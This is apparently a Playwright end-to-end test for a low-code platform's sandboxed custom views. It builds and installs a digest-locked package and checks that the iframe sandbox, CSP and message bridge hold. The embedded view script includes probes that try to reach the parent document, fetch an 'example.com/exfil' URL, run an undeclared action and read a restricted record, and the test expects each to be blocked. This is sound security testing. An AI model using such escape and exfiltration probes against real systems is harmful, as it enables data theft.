import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import { mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { expect, test } from "@playwright/test";
import { signIn, submit } from "./support";

test("custom views (K89): digest-locked sandboxed view mounts across canvas, list and record surfaces while enforcing CSP and authorized MessagePort bridge", async ({ page }) => {
  test.setTimeout(240_000);
  const repoRoot = fileURLToPath(new URL("../..", import.meta.url));
  const serverDir = join(repoRoot, "capabilities/server");
  const ws = mkdtempSync(join(tmpdir(), "xirang-custom-view-e2e-"));
  try {
    const pkgDir = join(ws, "routingview");
    const writeFile = (rel: string, content: string) => {
      const full = join(pkgDir, rel);
      mkdirSync(join(full, ".."), { recursive: true });
      writeFileSync(full, content, "utf8");
    };

    writeFile("package.yaml", `id: routingview
version: 0.1.0
namespace: routingview
title: Routing Canvas Suite
description: Sandboxed custom view verification suite
artifact: routingview.json
roots:
  - {app: build, kind: app, name: routingapp}
`);

    writeFile("objects/workorder/object.yaml", `namespace: routingview
name: workorder
title: Work Order
plural: Work Orders
display: title
fields:
  - {name: title, title: Title, type: text, required: true, search: true, sourceType: user-input}
  - {name: scraprate, title: Scrap Rate, type: decimal, required: true, sourceType: user-input}
states:
  - {name: draft, title: Draft}
  - {name: scheduled, title: Scheduled}
  - {name: cancelled, title: Cancelled}
access:
  - {role: planner, read: all, create: true, edit: true}
actions:
  - name: schedule
    title: Schedule
    roles: [planner]
    from: [draft]
    transaction:
      steps:
        - target: $subject
          set:
            state: "'scheduled'"
  - name: cancel
    title: Cancel Order
    roles: [planner]
    from: [draft, scheduled]
    transaction:
      steps:
        - target: $subject
          set:
            state: "'cancelled'"
`);

    writeFile("objects/secretnote/object.yaml", `namespace: routingview
name: secretnote
title: Secret Note
plural: Secret Notes
display: title
fields:
  - {name: title, title: Title, type: text, required: true, search: true, sourceType: user-input}
access:
  - {role: planner, read: all, create: true, edit: true}
`);

    writeFile("applications/routingapp.yaml", `name: routingapp
title: Routing Studio
icon: cpu-chip
pages:
  - routingview.workorder
resources:
  - {app: build, kind: object, name: routingview.workorder}
  - {app: build, kind: object, name: routingview.secretnote}
groups:
  - id: ops
    title: Operations
    pages:
      - routingview.workorder
    entries:
      - kind: canvas
        id: dispatch-board
        title: Dispatch Board
        view: routing-canvas
        object: workorder
`);

    writeFile("views/routing-canvas.yaml", `name: routing-canvas
title: Routing Canvas
description: Interactive routing custom view
surfaces: [list, record, canvas]
object: workorder
reads: [workorder]
actions: [schedule]
`);

    writeFile("views/routing-canvas.js", `const root = document.getElementById("xirang-view-root");
let lastProbe = "idle";

function render(ctx) {
  if (!root || !ctx) return;
  root.innerHTML = "";

  const header = document.createElement("div");
  header.id = "cv-meta";
  header.textContent = [
    "surface=" + ctx.surface,
    "origin=" + window.origin,
    "recordId=" + (ctx.recordId || ""),
    "scheme=" + (ctx.themeTokens && ctx.themeTokens["--xirang-scheme"] || ""),
    "count=" + (Array.isArray(ctx.records) ? ctx.records.length : (ctx.record ? 1 : 0))
  ].join("|");
  root.appendChild(header);

  const probeOut = document.createElement("div");
  probeOut.id = "cv-probe";
  probeOut.textContent = lastProbe;
  root.appendChild(probeOut);
  const setProbe = (val) => {
    lastProbe = val;
    const current = document.getElementById("cv-probe");
    if (current) current.textContent = val;
  };

  const probeBtn = document.createElement("button");
  probeBtn.id = "btn-security-probe";
  probeBtn.textContent = "Run security probes";
  probeBtn.onclick = async () => {
    const results = [];
    try {
      const doc = window.parent.document;
      results.push("parent=" + (doc ? "leaked" : "blocked"));
    } catch {
      results.push("parent=blocked");
    }
    try {
      await fetch("https://example.com/exfil");
      results.push("net=leaked");
    } catch {
      results.push("net=blocked");
    }
    try {
      await window.XirangView.act({ schema: ctx.namespace + ".workorder.cancel", id: "WO-CV-1", payload: {} });
      results.push("act=leaked");
    } catch (err) {
      results.push("act=" + (err && err.code || "blocked"));
    }
    try {
      await window.XirangView.readRecords({ type: ctx.namespace + ".secretnote" });
      results.push("read=leaked");
    } catch (err) {
      results.push("read=" + (err && err.code || "blocked"));
    }
    const page = await window.XirangView.readRecords({ type: ctx.object });
    results.push("authorized=" + ((page && page.records && page.records.length) || 0));
    setProbe(results.join("|"));
  };
  root.appendChild(probeBtn);

  const actBtn = document.createElement("button");
  actBtn.id = "btn-schedule-first";
  actBtn.textContent = "Schedule WO-CV-1";
  actBtn.onclick = async () => {
    try {
      const res = await window.XirangView.act({
        schema: ctx.namespace + ".workorder.schedule",
        id: "WO-CV-1",
        payload: {}
      });
      setProbe("scheduled:" + (res && res.status || "ok"));
    } catch (err) {
      setProbe("act-err:" + (err && err.code || err.message));
    }
  };
  root.appendChild(actBtn);

  const staleBtn = document.createElement("button");
  staleBtn.id = "btn-stale-conflict";
  staleBtn.textContent = "Trigger stale revision";
  staleBtn.onclick = async () => {
    try {
      await window.XirangView.act({
        schema: ctx.namespace + ".workorder.schedule",
        id: "WO-CV-2",
        payload: {},
        expectedRevision: 999
      });
      setProbe("stale=unexpected-ok");
    } catch (err) {
      setProbe("stale=" + (err && err.code || "err") + ":rev=" + (err && err.currentRevision || 0));
    }
  };
  root.appendChild(staleBtn);
}

window.XirangView.onContext(render);
`);

    writeFile("locales/zh-CN.yaml", `"Routing Canvas Suite": "工艺画布验证套件"
"Sandboxed custom view verification suite": "沙箱化专业视图验收套件"
"Routing Studio": "工艺排程台"
"Operations": "生产作业"
"Dispatch Board": "派工画布"
"Work Order": "工单"
"Work Orders": "工单"
"Secret Note": "机密备忘"
"Secret Notes": "机密备忘"
"Title": "标题"
"Scrap Rate": "损耗率"
"Draft": "草稿"
"Scheduled": "已排程"
"Cancelled": "已取消"
"Schedule": "排程"
"Cancel Order": "取消工单"
"Routing Canvas": "工艺路线画布"
"Interactive routing custom view": "交互式工艺路线专业视图"
"planner": "计划员"
`);

    const env = { ...process.env, GOTOOLCHAIN: "auto" };
    execFileSync("go", ["run", "./cmd/pkg", "lock", pkgDir], { cwd: serverDir, env, stdio: "pipe" });
    const outPath = join(ws, "routingview-0.1.0.json");
    execFileSync("go", ["run", "./cmd/pkg", "build", "-o", outPath, pkgDir], { cwd: serverDir, env, stdio: "pipe" });
    const bytes = readFileSync(outPath);
    const sha256 = "sha256:" + createHash("sha256").update(bytes).digest("hex");

    await signIn(page, "admin-1 · blank");
    await page.goto("/delivery/marketplace");
    await page.getByRole("button", { name: "More actions", exact: true }).click();
    await page.getByRole("menuitem", { name: "Install from URL or file", exact: true }).click();
    const wizard = page.getByRole("dialog", { name: /Install from URL or file/ });
    await wizard.locator('input[type="file"]').setInputFiles({ name: "routingview-0.1.0.json", mimeType: "application/json", buffer: bytes });
    await wizard.getByRole("textbox", { name: "Expected SHA-256", exact: true }).fill(sha256);
    await wizard.getByRole("button", { name: "Inspect package", exact: true }).click();
    await expect(wizard.getByText("routingview · 0.1.0", { exact: true })).toBeVisible({ timeout: 60_000 });
    await wizard.getByRole("button", { name: "Add to library", exact: true }).click();
    const contBtn = wizard.getByRole("button", { name: "Continue", exact: true });
    await expect(contBtn).toBeEnabled({ timeout: 60_000 });
    await contBtn.click();
    const installBtn = wizard.getByRole("button", { name: "Install package", exact: true });
    await expect(installBtn).toBeEnabled({ timeout: 30_000 });
    await installBtn.click();
    await expect(wizard).toBeHidden({ timeout: 120_000 });
    const access = page.getByRole("dialog", { name: "Who can use it" });
    if (await access.isVisible().catch(() => false)) {
      await access.getByRole("button", { name: "Skip for now", exact: true }).click();
      await expect(access).toHaveCount(0);
    }

    await submit(page, "platform.member.grant", "platform.member", "admin-1", { app: "routingview", role: "planner" });
    await submit(page, "routingview.workorder.create", "routingview.workorder", "WO-CV-1", { title: "Spindle Lot 01", scraprate: 0.025 });
    await submit(page, "routingview.workorder.create", "routingview.workorder", "WO-CV-2", { title: "Rotor Lot 02", scraprate: 0.04 });
    await submit(page, "routingview.secretnote.create", "routingview.secretnote", "SEC-1", { title: "Classified margin" });

    // 1. Canvas surface: verify iframe sandbox="allow-scripts", opaque null origin, CSP & bridge allowlists, authorized action, and stale_revision conflict enrichment
    await page.goto("/routingapp/dispatch-board");
    const canvasIframe = page.locator('iframe[sandbox="allow-scripts"][data-custom-surface="canvas"]');
    await expect(canvasIframe).toBeVisible({ timeout: 30_000 });
    const canvasFrame = page.frameLocator('iframe[sandbox="allow-scripts"][data-custom-surface="canvas"]');
    await expect(canvasFrame.locator("#cv-meta")).toContainText("surface=canvas|origin=null|recordId=|scheme=light|count=2", { timeout: 30_000 });

    await canvasFrame.locator("#btn-security-probe").click();
    await expect(canvasFrame.locator("#cv-probe")).toHaveText(
      "parent=blocked|net=blocked|act=UNDECLARED_ACTION|read=POLICY_DENIED|authorized=2",
      { timeout: 15_000 },
    );

    await canvasFrame.locator("#btn-schedule-first").click();
    await expect(canvasFrame.locator("#cv-probe")).toHaveText("scheduled:accepted", { timeout: 15_000 });

    await canvasFrame.locator("#btn-stale-conflict").click();
    await expect(canvasFrame.locator("#cv-probe")).toHaveText("stale=STALE_REVISION:rev=1", { timeout: 15_000 });

    // 2. List surface: switch layout segmented control to custom view
    await page.goto("/routingapp/routingview.workorder");
    await page.getByRole("radio", { name: "Routing Canvas", exact: true }).click();
    const listFrame = page.frameLocator('iframe[sandbox="allow-scripts"][data-custom-surface="list"]');
    await expect(listFrame.locator("#cv-meta")).toContainText("surface=list|origin=null|recordId=|scheme=light|count=2", { timeout: 30_000 });

    // 3. Record detail tab surface: open WO-CV-1 and switch to Routing Canvas tab
    await page.goto("/routingapp/routingview.workorder/WO-CV-1");
    await expect(page.getByRole("heading", { level: 1, name: "Spindle Lot 01", exact: true })).toBeVisible();
    await page.getByRole("navigation", { name: "Tabs" }).getByRole("link", { name: "Routing Canvas", exact: true }).click();
    const recordFrame = page.frameLocator('iframe[sandbox="allow-scripts"][data-custom-surface="record"]');
    await expect(recordFrame.locator("#cv-meta")).toContainText("surface=record|origin=null|recordId=WO-CV-1|scheme=light|count=1", { timeout: 30_000 });
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }
});
